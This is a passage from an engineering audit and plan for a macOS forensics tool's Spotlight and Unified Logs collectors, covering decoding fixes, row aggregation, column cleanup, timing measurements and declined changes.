| `user_tags` | `kMDItemUserTags` | Deliberate human acts, the highest-intent signal in the column. 4 rows today. |
| `finder_comment` | `kMDItemComment` | Deliberate human act. 12 rows today. |
| `shared_via`, `shared_with` | `kMDItemUserSharedSent{Transport,Recipient,Sender,SenderHandle}` | Communication evidence. 5–8 rows. |
| `finder_flags` | `_kMDItemFinderFlags` | **Decoded**, and only when non-zero. Documented bits: `0x4000` Invisible, `0x0400` Custom icon, `0x8000` Alias, `0x1000` Name locked, and so on. Undocumented bits are shown raw. Non-zero on 84 rows. "Invisible" is a hiding indicator worth a column, not 221k zeros. |

**Derived columns.** These are decoded facts, not scores. Severity stays in the analyzer, per §4.

- `activity_summary`, e.g. "Opened 7 times, last 2026-…; added to Downloads 2026-…; downloaded from
  <domain>". Built only from the columns above.
- `risk_indicator` with fixed decoded strings, as values that exist:
  - "Hidden by Finder invisible flag"
  - "Downloaded from the internet (has where-from URL)"
  - "Indexed file no longer on disk", which is the existing `liveness` `ProvablyAbsent`

**Drop**, each for a measured reason (§4C):

| Key | Reason |
|---|---|
| `_kMDItemInterestingDate` | Equals `kMDItemContentModificationDate` on 221,558 of 221,558, and is never present without it |
| `kMDItemDateAdded_Ranking`, `kMDItemContentModificationDate_Ranking` | Day-truncated ranking copies. Same family as the `_Ranking` keys §10.7 already dropped. |
| `_kMDItemGroupId`, `_kMDItemFromImporter` | Indexer bookkeeping |
| `kMDItemPhysicalSize` | Allocation size; `file_size` answers the question |
| `kMDItemContentTypeTree` | After D-C, **if** P5 confirms it is fully determined by `content_type` (0 of 460 content types vary today, but that measurement is on mis-decoded values) |
| `title` | When equal to `file_name` after D-D |
| `finder_label` | When `0`/None: "None" on 221,680 rows answers nothing. A real label still shows. |
| `where_froms_fidelity` | The same paragraph on every row that has one. Move it to one footprint line. |

**Re-decide after D-C:** `kMDItemSupportFileType`. Its current value is the mis-decode, so its real
distribution is unknown.

**Projected `other_properties` size:** **146.6 MB → 4.3 MB** (−97%) once the 14 keys above are
promoted or dropped, measured by replaying the key removal. The promoted columns add part of that
back as named fields. Per-host-constancy keys that carry evidence in their non-default state, such as
`kMDItemIsShared`, stay, per the Phase-3 round-three lesson 2.

### 12.8 Build order

| Step | What | Gate | Risk |
|---|---|---|---|
| 1 | D-D: strip at `\x16\x02`; `title` only when ≠ `file_name` | none; isolated string transform | Low |
| 2 | D-A disclosure text only (state the drop truthfully) | none | Low |
| 3 | D-C: load dbStr-4/5; flag-selected `0x0F`; `0xFEFFFFFF` sentinel | **P1 + P2** | Medium |
| 4 | D-A: full value-type table plus multi-value framing | **P3**; GT image extended with multi-date / float64 attributes where `xattr`-seedable | **Highest**, because it touches every record |
| 5 | D-B: header-only ancestor map for every record; fact cap moves to emission | **P4**; GT image depth/size test | Medium |
| 6 | Elevated re-sweep; P5 oracle; record the new population | main session | — |
| 7 | §12.5 `PathFields` + S1–S8 as `sub: "Spotlight Store"` rules, **re-replayed on real `reconstructed_path`** with the §12.6 survival table re-run by name | step 6 | Medium |
| 8 | §12.7 columns | step 6 | Low |
| (9) | `fsgetpath` fallback | only if §12.9-1 says yes, and only for P4's genuinely-absent ancestors | Medium |

**Tests the builder owes**, on top of synthetic vectors for each value type:

- A real-host **tripwire.** On macOS, elevated, when the Data-volume store resolves:
  - at least one row has `path_complete` True
  - at least one row has a non-empty `last_opened_utc`
  - `kind` is not a function of `content_type` (more than one kind for `public.folder`)
- Each check skips cleanly when unelevated or on another OS.
- This is the FsEvents lesson again: synthetic vectors passed for this collector while 221k rows had
  no path and a wrong kind.

**Build status, 2026-10-09 (Sonnet builder). Steps 1, 3, 4, 5, 7 (rules and `PathFields`) and 8 are built; step 6 and the replay of step 7 are the main session's.**

- **D-D, D-C, D-A, D-B built and verified without root**, on a purpose-built APFS image (12,081 entries, depth 12) and on the two per-user CoreSpotlight stores. Image: 55 of 9,679 records became facts before, 9,678 after; `path_complete` 55 of 55 before (on the 55), 9,678 of 9,678 after, every path existing with a matching inode; Kind, content type, content-type tree and size agree with `mdls` on 264 of 264 sampled items. Per-user stores: records dropped as undecodable 9,321 of 10,810 (86%) and 1,082 of 3,301 (33%) before, 1 each after (the store's own plist record); last-opened / use-count / used-dates 0 before, 2,667 after.
- **The root cause was larger than the plan's table.** Beyond `0x0A`, `0x08`/`0x09` widths and multi-value framing, a `0x0E` blob with attribute flags `0x80` declares a length one byte longer than the bytes that follow (Khatri: "len is one byte less"). Per-user `_kMDItemPrimaryTextEmbedding` is one, and that single rule moved the per-user truncation from 86% to 0.01%. Not yet confirmed to be the dominant cause on the Data-volume store: probe P3 still decides that.
- **Kind on the volume store is a `0x0B` localized list (flags `0x83`), not only a `0x0F` through dbStr-5.** Both exist side by side in one attribute table. The list is translations of one value; the English element is chosen (language `en`, else `en_*`), which matches `mdls`. First-element would be wrong: it can be an internal pasteboard type name.
- **Rules S1-S9 are in `noise-rules.json` as 75 `mac-sp-*` entries (S9, seven build-output rules, added after the replay; see 12.8a) and were NOT replayed on real `reconstructed_path` values.** S3 covers browser-extension code only; browser-shipped components (the plan's 9,982-row wallet case) have no path convention that can be written without real-path measurement, so they are left for the replay. S4 is path-only (`Library/Logs/**`); the `content_type == com.apple.log` clause is a content-type-alone rule, which section 12.6 itself declines.
- **Decision (coordinator, 2026-10-09): unscoped rules do NOT match `reconstructed_path`.** Adding the field would have exposed Spotlight rows to all 27 unscoped rules (`dev-vendor`, `dev-git-internals`, `dev-build-obj` and others), and `dev-vendor` already classified a synthetic `Documents/Extensions/vendor/...` file. `NoiseClassifier.MatchPathRule` now skips a rule with no `sub` on that field; `mac-sp-s8-caches` is the Spotlight-scoped twin of `mac-caches`. The 27 can be widened to Spotlight only after the elevated real-path replay counts their hits under user folders.
- Parser retention cap stays 400,000 but now counts only non-system-owned records, which are set aside as they are decoded; every record is still walked for the ancestor map. Both counts are in the footprint line.
- Disclosed ceilings found on the image: `store.db` at an instant need not hold every indexed item (2,406 of 12,081 seeded entries were absent although `mdfind` found them), and Spotlight does not index bundle interiors or user `Library/Caches`. Paths in the index are Unicode-NFD.
- **Not verified:** `kMDItemLastUsedDate` / `kMDItemUsedDates` on a volume store (an image file cannot be "opened" without driving a user application; the per-user stores do carry them), and everything that needs the Data-volume store: P1 to P5.

### 12.8a Decided (moved out of 12.9)

- **S1 under user-content roots (user, 2026-10-09): CLASSIFY.** Package and dependency trees (`site-packages`, `node_modules`, venvs and the rest of S1) are classified inside Desktop, Documents, Downloads and cloud folders exactly as anywhere else (3,970 rows at planning time). The user's own files around them survive, and a row an analyzer scored Medium or above inside one survives too. No exemption for user-content roots.
- **S4 carve-out (coordinator, 2026-10-09):** `Library/Logs/DiagnosticReports/` is exempt from `mac-sp-s4-library-logs` through the rule's `except` glob, because a crash report can be the only trace that a non-Apple binary ran.

- **S9 unscoped build-output rules widened to Spotlight (user, 2026-10-09); Android res/* deliberately not widened.** Six Spotlight-scoped twins (`bin/Debug`, `bin/Release`, `obj`, `matplotlib`, `_rels`, `[Content_Types].xml`; `Python.framework` is already covered by S7 `?*.framework`) after the real-host replay (reports/spotlight-r4: 3,280 / 2,225 / 780 / 226 / 8 / 2 / 1 hits) showed every hit was build output under Desktop dev projects or a PyInstaller dist. The Android `res/*` rules were not widened because they hit user project source (`strings.xml`, `google_maps_api.xml`).
- **Known divergence (follow-up, not changed in this pass):** Spotlight now exempts `Library/Logs/DiagnosticReports/` from S4, while the FSEvents `crash-diagnostic-report` rule still removes the same crash reports. Align FSEvents in a later pass.

### 12.9 Decisions that need the user

1. **`fsgetpath` live-path fallback** for ancestors genuinely absent from the index:
   - It is a new code path. It is a libc call, not a child process.
   - It opens no file and changes no timestamp.
   - It works on live targets only.
   - It reports a *current* location, so its rows get a distinct fidelity string.
   - Recommendation: **decide after P4.** If D-A/D-B leave fewer than 1% of rows unresolved, it is
     not worth a new mechanism.
2. **Parse budget.** Lifting the 400,000 cap means walking at least 462,122 records per generation
   (P4 gives the real number). Keeping full property dictionaries only for emitted records keeps
   memory flat. The cost is wall time on a Lab-tier module. Accept it, or set a new disclosed time
   budget.
3. **`mdls` as a verification oracle** in the main session's harness: read-only, never shipped,
   never in the scan path. Needs a yes because it queries the live `mds` daemon on the operator's
   machine.

### 12.10 Sources

- Khatri, `spotlight_parser` source:
  https://github.com/ydkhatri/spotlight_parser (`spotlight_parser.py`, read 2026-10-09), and
  release notes: https://github.com/ydkhatri/spotlight_parser/releases
- `mac_apt` SPOTLIGHT plugin source: https://github.com/ydkhatri/mac_apt (`plugins/spotlight.py`)
- libyal dtformats, "Apple Spotlight store database file format":
  https://github.com/libyal/dtformats/blob/main/documentation/Apple%20Spotlight%20store%20database%20file%20format.asciidoc
- Oakley, "A deeper dive into Spotlight indexes" (2025-07-30):
  https://eclecticlight.co/2025/07/30/a-deeper-dive-into-spotlight-indexes/
- XNU `bsd/sys/fsgetpath.h`: https://github.com/apple/darwin-xnu/blob/main/bsd/sys/fsgetpath.h
- VFSForGit issue #338 (fsid + inode path resolution in user mode):
  https://github.com/microsoft/VFSForGit/issues/338
- Magnet Forensics, Mac artifact support (Spotlight Records, kMDItemWhereFroms):
  https://www.magnetforensics.com/blog/2019-in-review-mac-support-updates-in-magnet-axiom/ and
  https://www.magnetforensics.com/blog/what-upcoming-mac-artifacts-and-features-you-can-expect/
- "macOS File System Events: The Power of Spotlight" (last-opened / use-count uniqueness):
  https://www.cyberengage.org/post/macos-file-system-events-the-power-of-spotlight
- forge-work DFIR knowledge base, Spotlight metadata index:
  https://forge-work.com/dfir/knowledge/artifacts/macos-spotlight


## 13. macOS Unified Logs — Forensic Relevance pass (audit and plan, 2026-10-09)

**Scope.** `MacUnifiedLogCollector` (`74d716e`, Gateway #25 `docs/gateways/macos-unified-logs.md`), both
sub-artifacts: `Unified Logs` (Live tier of `macos.artifacts`) and `Unified Logs (Lab)` (Lab tier of
`macos.artifacts.lab`). It shipped without this pass, a timing check or a parallel-scan check. This
section is the audit and the plan. **No code was changed.**

**Baselines (all read-only, python over `facts.json` / `footprint.json`):**

| Run | What it is | Live facts | Lab facts |
|---|---|---|---|
| `reports/unified-logs-elevated/2026-CF-0905` | elevated, Live only, current build | 78 | n/a |
| `reports/unified-logs-2026-10-09/2026-CF-0902` | unelevated, Live + Lab together, older build (no `user_source`) | 79 | 102 |
| `reports/spotlight-r4/2026-CF-0910` | elevated full Lab sweep, current build, **Lab UL only** (Live not selected) | n/a | 101 |

Same Apple Silicon host, Darwin 27, 8 cores, 1.0 GB in `/var/db/diagnostics`. Retained window about
9 to 11 days. I also ran `log show` directly (the same read-only call the tool makes) to time clauses
and probe two message shapes; those numbers are marked "probe".

### 13.1 Verdict in one table

| | Live | Lab |
|---|---|---|
| Row noise (fails the §1a "asleep" test) | **None.** 78 of 78 rows record a person's act. | **Yes, three shapes**: Bluetooth flapping, a Dropbox crash loop, and lock/sleep/wake chatter that is one act split in three. |
| §2c inflation | Small: one unlock is already one row (Touch ID folded, 24 folded). | **83 rows for 28 lid-close absences.** |
| Defects found | Predicate cannot see successful `sudo` on this OS (13.2.1). | `Device connected` never occurs, so `connect_count` is always 0 (13.2.2). |
| Columns | 17 columns, 50% filled; 8 of 9 shapes carry a constant `message`/`process_path`; raw Apple keys. | 26 columns, **25% filled**; same, plus raw wake-cause strings. |
| Time | **52 s of a 54 s scan.** It is the whole critical path. | **206 to 244 s.** Longer than Spotlight (146 s), so it extends the tier. |
| Verdict | Keep all rows; fix timing, columns, one disclosure. | Aggregate, fix the Bluetooth defect, cut time by splitting the pass. |

Nothing here needs `noise-rules.json` or `NoiseClassifier`. **Every row removal is aggregation (§2c)
inside the collector.** Hard-exclude was already done by the predicate (the gateway measured
896,853 machinery rows it never reads). Classify-then-drop has nothing to classify: no rule can
describe a row by path or object here, only by shape and neighbours.

### 13.2 Measured composition and the §1a / §2c test

#### Live (`0905`, 78 facts, 122 matched rows)

| Event | Facts | Records | Verdict |
|---|---:|---:|---|
| Password Rejected | 44 | 64 | **KEEP.** See 13.2.3. A wrong password typed is a person's act. |
| Screen Unlocked | 25 | 25 | **KEEP.** 24 Touch ID, 1 password or other. 24 Touch ID Match rows were already folded in (122 = 78 + 20 merged + 24 folded). |
| Downloaded File Opened (Gatekeeper) | 6 | 6 | **KEEP.** `sidecar` twice 42 s apart is two opens. |
| Sudo Authentication Failure | 3 | 3 | **KEEP, disclose.** See 13.2.1. |
| Sudo Command (success), SSH x3, Screen Sharing, Console Login, Touch ID Rejected, Password Changed x2, Gatekeeper Blocked, XProtect, Profile | 0 | 0 | **Not exercised on this host.** Sudo success is *dead on this OS* (13.2.1); the rest are unverified (13.7). |

Asleep test: nothing in Live survives it as machinery. The predicate is already narrow (`process ==`
first), so there is no Live noise to remove. One unlock is one row, already. Do not modify for the
sake of it.

##### 13.2.1 Defect: macOS does not log a successful `sudo` command (probe)

`log show --last 3d --predicate "process == 'sudo' AND eventMessage CONTAINS 'COMMAND='"` returns
**only** `a password is required ; ... COMMAND=/usr/bin/true` (failures). `sudo` processes ran at
20:34 and 20:37 the same day and wrote "Reading config" and `libsystem_info` rows, but no `COMMAND=`
line. The elevated sweep itself ran under `sudo` and left no row. So `Sudo Command` can never fire
here, and the gateway's headline "sudo is the attacker playbook" claim does not hold for the unified
log on this macOS. The shell-history collector is the only sudo record.

Consequences:
- All 3 "Sudo Authentication Failure" rows are `sudo -n true` from this repo's own launcher
  (`tools/run-gui-elevated.sh:132`). On a case this is the **examiner's** probe. It is also a classic
  attacker idiom ("do I have passwordless sudo"), so it must **not** be filtered (13.6 D4).
- Absence of sudo rows must be disclosed as "macOS does not record successful sudo here", not as
  "no sudo happened". This is the Real-Host Gate's "broken and legitimately empty look identical"
  case, and it is the disclosure, not a code path, that fixes it.

##### 13.2.2 Defect: Bluetooth `Device connected` never exists (probe)

`bluetoothd` category `Server.TimeLine.Device` has exactly four message shapes over the retained
window: `Device ready` 149, `Device disconnected` 149, `Device connecting` 141, `Device disconnecting`
141. There is **no `Device connected`**. The collector's clause matches only disconnects, so every
Lab Bluetooth row reads `connect_count = 0`, `disconnect_count = N` (3 of 3 rows, 119 records). A
reader would conclude the phone only ever leaves. This is a parser defect, not noise: **fix it
(`Device ready` is the connect), do not hide it.**

##### 13.2.3 Password Rejected: 44 rows, why they stay

Replayed against Screen Locked and Screen Unlocked (90 s window): 13 within 90 s of an unlock, 11
within 90 s of a lock, **20 near neither**. Those 20 are not provably machinery: at least one cluster
(`2026-10-09 00:47:17` and `:21`) sits next to an `osascript` loginwindow check-in, which is a password
prompt of the tool launcher's own, i.e. a person typing. Others recur as singleton pairs near 09:06 and
09:22 UTC on two days, which *looks* periodic but cannot be attributed: the requester is `<private>`
and opendirectoryd logs no caller. **Do not drop, do not burst-merge** (13.6 D1, D2). Add the derived
`followed_by_unlock_s` so the examiner can split lock-screen typos from other prompts (C3).

#### Lab (`0910`, 101 facts, 234 matched rows)

| Event | Facts | Records | Asleep test | §2c |
|---|---:|---:|---|---|
| Screen Locked | 28 | 28 | person closes the lid, so OK | **24 of 25 locks are followed by a Sleep within 60 s: one act.** |
| System Sleep | 28 | 28 | all `Clamshell Sleep` (a person) | merged with the lock above |
| System Wake | 27 | 27 | 18 lid + user activity, 4 HID, 2 USB-C plug: all person-driven | **25 of 28 sleeps pair to the next wake** |
| Application Crash | 10 | 10 | **FAIL:** all 10 are `DropboxActivityProvider`, 6 of them within 50 s on 10-08 (crash loop) | one loop is one event |
| Bluetooth Device Activity | 3 | 119 | **FAIL as rows:** one iPhone, one row per UTC day | one device is one row |
| AirDrop Transfer | 3 | 3 | OK, a person sent it | none |
| User Logout | 1 | 1 | OK | none |
| System Extension State | 1 | 18 | OK (AdGuard network extension; already deduplicated to 1) | none |
| USB, Network Share, Safe Storage, Firewall | 0 | 0 | **not exercised** | n/a |

Lock + Sleep + Wake is **83 rows for 28 absences** (one lid-close, one lid-open). Paired replay:
28 sleep-led sessions (25 with a wake, 3 sleeps with no wake before the next sleep), plus 2 wakes and 2
locks that match nothing. The 28 absences last 0.001 to 21.9 h (median 3.3 h); 2 are under 5 min.

### 13.3 Column audit (§4)

Live: 17 distinct columns, **50% filled** (8.5 of 17 per row). Lab: 26 columns, **25% filled** (6.4 of
26). Size is irrelevant (38.7 KB and 48.8 KB); the cost is a table an examiner cannot read.

| Column | Finding | Action |
|---|---|---|
| `process` = `"loginwindow (644)"` | PID fused to the name. A PID is volatile and meaningless to an examiner. 5 distinct PIDs for one daemon across Gatekeeper rows. | Name only, label `Logging Process`. Drop PID (the footprint log keeps the scan's own). |
| `process_path` | **Constant per event** (100% on every shape) because the trust rule already proved it is a system path. | Emit **only** for `Log Entry From Non-System Binary`, where it is the finding. |
| `outcome` | Constant per event except sudo/ssh/sharing/Gatekeeper/AirDrop. Implied by the event name for Unlock/Rejected. | Keep only where it varies; label `Outcome`. |
| `message` | **Identical text on 100% of rows** for Screen Unlocked (25), Locked (28), Sleep (28), Logout (1): an Objective-C selector string. Repeated ×N verbatim in merged rows (Password Rejected `---` joins). | Omit when equal to the event's constant template, and record each template **once** in the footprint line. Keep it where it carries undecoded data (Gatekeeper dictionary, AirDrop JSON, XProtect JSON). Dedupe identical joined copies as `text ×N`. |
| `user_source` = `"logging process uid"` / `"log message"` | Jargon. | Rename `Account Source`, values `Named in the log message` / `Owner of the logging process`. Never a filter (CLAUDE.md §1b: that uid is the writer). |
| `risk_indicator` = `LSRiskCategoryUnknown` | Raw Apple key. Same value on 4 of 6 rows. | Decode: `Unknown risk (no safe type match)` / `Safe content type`; keep raw as `risk_raw`. |
| `reason` on System Wake: `smc.sysState.Wake(0x70070000) lid SMC.OutboxNotEmpty/UserActivity Assertion` | Cryptic, 3 distinct values. | `Wake Cause`: `Lid opened (user activity)` / `Keyboard or trackpad` / `USB-C cable plugged in`. |
| `size_bucket` = `"5M"` | Raw bucket. | `Approx. Size` = `about 5 MB`. |
| `connect_count` | **Constant 0**, wrong (13.2.2). | Fix, then keep. |
| `device_id`, `team_id`, `version` | Needed identifiers; not constant. | Keep. |
| Account on Lock/Unlock/Logout | **Absent on 100%**: `loginwindow` writes as root, uid below 500, so `MakeRow` correctly refuses it (§1b). | Disclose only. No field names the console user at that instant. DECLINE a guess (D6). |
| Union table | 8 to 12 event shapes in one table; `command`/`run_as`/`working_directory`/`terminal`/`failure_reason` exist for 3 rows of 78. | Add one `summary` column (C1) as the headline; per-shape columns stay as detail. |

**Derived intelligence proposed (§4B)**, all decoded facts, never scores (`Severity = null`):
- `summary`: one plain sentence per row. "Unlocked with Touch ID." / "Wrong password for priyanshu (x2)." / "sudo /usr/bin/true as root failed: a password is required (in /Users/priyanshu/Desktop/Forensic Tool/ForenSight)."
- `followed_by_unlock_s` on Password Rejected: seconds to the next successful unlock within 120 s, else empty. Splits lock-screen typos (about 24 of 44) from other prompts.
- Gatekeeper: `content_type` from `LSDownloadContentTypeKey`, `opened_via` from `operation` (`lsopen` = opened through Launch Services, i.e. double-click or `open`), and `name_changed_since_download` when `LSDownloadSuggestedFilenameKey` differs from the file name. All three are already in the message the collector reads.
- Away Session (C5): `lid_closed_at`, `woke_at`, `away_duration`, `screen_locked` (yes/no), `wake_cause`.

### 13.4 Timing and the parallel scheduler

**Tier share (footprint.json, `Unified Logs ... tier — N fact(s) in X s`):**

| Run | UL tier | Scan wall | UL share | Note |
|---|---:|---:|---:|---|
| `0905` Live only | **52.3 s** | about 54 s | **97%** | every other macOS Live tier finishes in under 1 s |
| `0902` Live + Lab | Live 58.7 s, Lab **205.7 s** | about 208 s | **99%** | both children spawned in the same millisecond |
| `0910` full Lab | Lab **244.2 s** | collection phase 244 s of about 612 s | 40% of the whole scan, **100% of the collection phase** | FSEvents 15 s, Spotlight 146 s, UL 244 s |

`docs/PLAN-PARALLEL-SCAN.md` §0 promised **about 20 to 24 s** for the macOS Live scan. Unified Logs
made it about **54 s**. It is now the critical path of every macOS scan, Live or Lab.

**Are `log show` runs serial?** No. The tier is started first and awaited last
(`MacArtifactsModule.cs:89`, `MacArtifactsLabModule.cs:75`), so it overlaps its siblings. **But each
tier is one `log show` process, and a `log show` is single-threaded**: it sits at about 90% of one
core (`ps`, 8 cores available). So each tier runs on one core for its whole duration and seven cores
idle.

**Where the time goes (probe, one `log show` per clause group, sequential, 1.0 GB store):**

| Clause group | Rows | Seconds | Tier |
|---|---:|---:|---|
| `kernel` + `USBMSC` | **0** | **90** | Lab |
| `sharingd` + `ReportCrash` + `sysextd` + `NetAuthSysAgent` + `socketfilterfw` | 38 | 46 | Lab |
| `loginwindow` (lock / logout) | 24 | 26 | Lab |
| `powerd` | 604 before the `Maintenance` filters | 8 | Lab |
| `bluetoothd` | 149 | 8 | Lab |
| `securityd` | 1 | 7 | Lab |
| **Lab sum** | | **185** | measured combined pass: 206 to 244 s |
| `loginwindow` (unlock / login / Touch ID) | 46 | 28 | Live |
| `opendirectoryd`, `CoreServicesUIAgent`, `sudo`, `sshd`, `screensharingd` | 66 | 10 | Live |
| XProtect + ManagedClient subsystems | 1 | 10 | Live |
| **Live sum** | | **48** | measured combined pass: 52 to 58 s |

Cost is **additive per process population**, not per matched row. That corrects the gateway's
"run time follows rows matched" (§1): the Lab pass matches 188 to 234 rows and takes four minutes;
the `kernel` clause alone matched nothing and costs 90 s. A combined OR predicate buys no sharing, so
one process gains nothing from one pass. **Splitting costs nothing and uses idle cores.**

**Live + Lab double-scan?** The two tiers read different clause sets (the Lab predicate is "ONLY the
Lab-only clauses", gateway §9), so no *rows* are duplicated. But **`loginwindow` is walked twice**
(about 26 + 28 s of CPU) because its Live and Lab clauses are separate passes. Both run in parallel on
different cores, so the wall-time cost is nil; the waste is CPU only.

**`LoadFor` declaration.**
- `macos.artifacts` (Live): no override, so `ModuleLoad.None`. Correct: it neither walks a volume nor
  writes bulk output. No change.
- `macos.artifacts.lab`: `ModuleLoad.VolumeScan` (`MacArtifactsLabModule.cs:38`, "conservative until
  measured"). The declaration is right for FSEvents/Spotlight, but it covers the **whole module,
  including the UL child**. UL Lab (244 s) outlives Spotlight (ended at 162 s) by **about 82 s**, and
  for that tail `macos.artifacts.lab` still holds the VolumeScan slot. `ScanRunner.RunCollectorsAsync`
  (`exclusive = VolumeScan | BulkOutput`) will not start `crossplatform.deletedfiles`,
  `.carving`, `.contentextraction` or `.filecategory` while it does. In `0910` only Lab modules ran,
  so the stall was invisible; in a full Lab sweep it adds up to 82 s to the volume-scan chain.
- UL does not need a new `ModuleLoad`. It is not a volume scan. **Making it finish before Spotlight
  does** (P1 below, Lab about 90 s versus 146 s) removes the tail without a new module id (a new id
  would mean re-sealing `entitlements.bin`, gateway §7) and without touching the scheduler.

**Concurrency safety if the pass is split (P1):**
- `Accumulator.AddLine` runs on `ProcessRunner`'s reader thread and mutates one `_rows` list. Use **one
  `Accumulator` per pass** and concatenate before `Finish`, or lock `_rows`. Per-pass accumulators are
  simpler and keep the per-pass malformed/exception counters separate.
- Touch ID folding (`Touch ID Match` into `Screen Unlocked`) and the 2 s merge only act on rows from
  the **same** process, so keeping `loginwindow` clauses together in one pass preserves them.
- Each pass gets its own timeout and its own footprint line. A slow kernel pass that times out must lose
  only USB rows, disclosed, not the whole tier.
- Cap the pass count, for example `min(passes, ProcessorCount / 2)`: `--parallel-modules` bounds
  *modules*, not child processes, and up to 4 other modules are running.
- More children means more `triage`/`log` entries in the unified log. Disclose the pass count in the
  existing self-footprint sentence.

### 13.5 Prioritised change list

Mechanism key: **A** = aggregate (§2c). **C** = column change. **H** = hard-exclude at collection.
**T** = timing/scheduling. **F** = defect fix. **D** = disclosure only. There is no classify-then-drop
item (13.1).

| # | Change | Mech. | Sub-artifact | Before to after |
|---|---|---|---|---|
| **P1** | **Split each tier's single `log show` into concurrent per-process-group passes.** Live: [loginwindow] ‖ [opendirectoryd, CoreServicesUIAgent, sudo, sshd, screensharingd] ‖ [XProtect, ManagedClient subsystems]. Lab: [kernel USBMSC] ‖ [loginwindow] ‖ [sharingd, ReportCrash, sysextd, NetAuthSysAgent, socketfilterfw] ‖ [powerd, bluetoothd, securityd]. Own accumulator, timeout and footprint line per pass. Facts must be **identical** to the single-pass output (replay). | T | both | Live **52 to about 28 s** (the loginwindow pass is the floor); Lab **206-244 to about 90 s** (the kernel pass), and below Spotlight's 146 s so the VolumeScan tail disappears. Rows: no change. Projection assumes the cold-store times above; concurrent passes contend for the page cache, so re-measure. |
| **P2** | **Decide the kernel `USBMSC` clause with the user (13.8).** It costs 90 s, matched 0 rows, and no USB-storage message of this OS has ever been observed. Recommended: keep it as its **own** pass (P1) with a 120 s timeout so it cannot hold the tier, and mark it *unverified on real hardware*. | T / D | Lab | Lab about 90 s with it, about **46 s** without it. Rows: 0 on this host either way. |
| **P3** | **Away Session**: pair each `System Sleep` with the next `System Wake` (before the next sleep) and the `Screen Locked` within 60 s before it, into one row. Keep unpaired locks, wakes and sleeps as their own rows (never dropped). Carry `record_count` and every raw message (cap 20, overflow counted). Order and count preserved in `lid_closed_at`, `woke_at`, `wake_cause`, `away_duration`, `screen_locked`. | A | Lab | **83 rows to 32** (28 sessions + 2 unpaired wakes + 2 unpaired locks). Lab total 101 to about 50. |
| **P4** | **Fix Bluetooth connect.** Replace the `Device connected` clause with `Device ready`. Group per **device across the retained window**, not per UTC day; add `days_active`. | F + A | Lab | Defect fixed (`connect_count` 0 to about 149). Rows **3 to 1** for this host (one iPhone, 3 days). |
| **P5** | **Crash loop**: merge `Application Crash` rows with the same `application` whose gap is 5 min or less into one row with `crash_count`, `first_crash`, `last_crash` and the report paths (cap 20, overflow counted). | A | Lab | **10 to 5** in `0910` (4 isolated crashes + one 6-crash loop); `0902`: 20 to 8. Not dropped: a crash report can be the only trace that a non-Apple binary ran (the Spotlight S4 carve-out, §12.8a). |
| **P6** | **Decode columns**: `Logging Process` without PID; `process_path` only for non-system binaries; `Account Source` rename; `risk_indicator` decoded with `risk_raw`; `Wake Cause`; `Approx. Size`; drop constant `message` and record the template once; dedupe identical joined copies as `text ×N`. | C | both | Live 17 to about 13 columns, Lab 26 to about 18; fill rate about 50% to 65% and 25% to 45%. Rows: no change. |
| **P7** | **Add `summary`, `followed_by_unlock_s`, and the Gatekeeper `content_type` / `opened_via` / `name_changed_since_download`.** | C | Live | Rows: no change. `followed_by_unlock_s` set on about 13 of 44 rejected-password rows. |
| **P8** | **Disclose the sudo ceiling** in the footprint line: "macOS does not record a successful `sudo` command in the unified log. Only failures appear; absence is not evidence. `sudo -n /usr/bin/true` rows are the examiner's or an attacker's non-interactive probe." Also list the event families **not exercised** on the real host (13.7). | D | both | No rows. Moves "empty" from ambiguous to explained. |
| P9 | One shared `loginwindow` pass for Live and Lab (`ScanMemo`) | T | both | **Deferred, low value.** Saves about 26 s of CPU on a core that is idle; wall time unchanged. Revisit only if P1 shows CPU contention. |

**Projected totals.** Live 78 to **78** facts (no row removal; columns and time only). Lab 101 to about
**43**: 83 lock/sleep/wake rows become 32 (-51), crashes 10 to 5 (-5), Bluetooth 3 to 1 (-2),
everything else unchanged (AirDrop 3, Logout 1, System Extension 1). On `0902` (unelevated, older
build) Lab 102 to about 44.

**Build order.** P1 first and alone: it is behaviour-preserving and the replay (facts byte-identical
to the single-pass output) proves it. P4 before P3, because the Bluetooth defect is real data
loss. P3 and P5 are the §2c aggregations. P6 and P7 are schema; do them in one commit so the report
data contract (`docs/report-data-contract.md`) changes once. P8 is a string.

### 13.6 Declined, with the reason

| # | Proposal | Reason for DECLINE |
|---|---|---|
| D1 | Drop the 20 Password Rejected rows near no lock or unlock | They cannot be attributed (requester is `<private>`, opendirectoryd logs no caller) and at least one cluster is a person typing at an `osascript` prompt. A credential failure is high-value; 44 rows cost nothing. Surface `followed_by_unlock_s` instead. |
| D2 | Burst-merge rejected passwords (e.g. 60 s) | Each wrong password is a separate act. The existing 2 s merge already joins the 2 to 3 opendirectoryd records one attempt produces (64 records to 44 rows). |
| D3 | Filter by `userID`, `uid`, or `login_uid` | CLAUDE.md §1b. `userID` is the writer: `loginwindow`, `opendirectoryd` and `sudo` run as root *while serving a human*. The collector already refuses a uid below 500 as an account (`MakeRow`). |
| D4 | Drop `sudo ... COMMAND=/usr/bin/true` as "the tool's own probe" | It is the examiner's *and* the attacker's idiom. Disclose it (P8); do not hide it. |
| D5 | Drop Screen Locked / Sleep as "auto-lock is machinery" | Gateway §5 excluded *auto-lock*; the Lab tier kept lock because the sleep reason here is `Clamshell Sleep` (a person). After P3 it is not a row of its own at all. |
| D6 | Resolve a console user for Lock/Unlock/Logout rows | No field names the user at that instant. Guessing from `/dev/console` at scan time would be the wrong person on a shared Mac. Disclose the absence. |
| D7 | `noise-rules.json` / `NoiseClassifier` rules for UL | No rule describes these rows by path or object; the only safe removal is aggregation, and a classify-then-drop rule would hide a Medium+ score on a lone row. |
| D8 | Shorten the window (`log show --last 3d`) to save time | Loses retained evidence the ring buffer still holds. P1 gets the speed without it. |
| D9 | Join `Screen Unlocked` (Live) to Away Sessions (Lab) in the collector | Different modules; Live cannot see Lab. That join belongs in an analyzer or report view ("away session ended with an unlock 2 s later"), as a follow-up, not here. |
| D10 | Drop System Extension State (18 records of the same extension) | Already deduplicated to 1 row. Its existence is the evidence that a network extension was installed; it is the only trace in this tier. |

### 13.7 What must survive, and what the host cannot prove

**Survival gate (replay on the new `facts.json`, by name and count, set equality not just totals):**
- Live: all 44 Password Rejected, all 25 Screen Unlocked (24 Touch ID + 1 password), all 6 Gatekeeper
  paths (`sidecar` x2, `sauce.mp4`, `ForenSight_Analyzer_Engine_Plan.pdf`, the `.html`, the
  screenshot), all 3 sudo failures. Live row count must stay **78**.
- Lab: the 3 AirDrop transfers, the logout, the AdGuard extension, and **all 28 sleeps / 27 wakes /
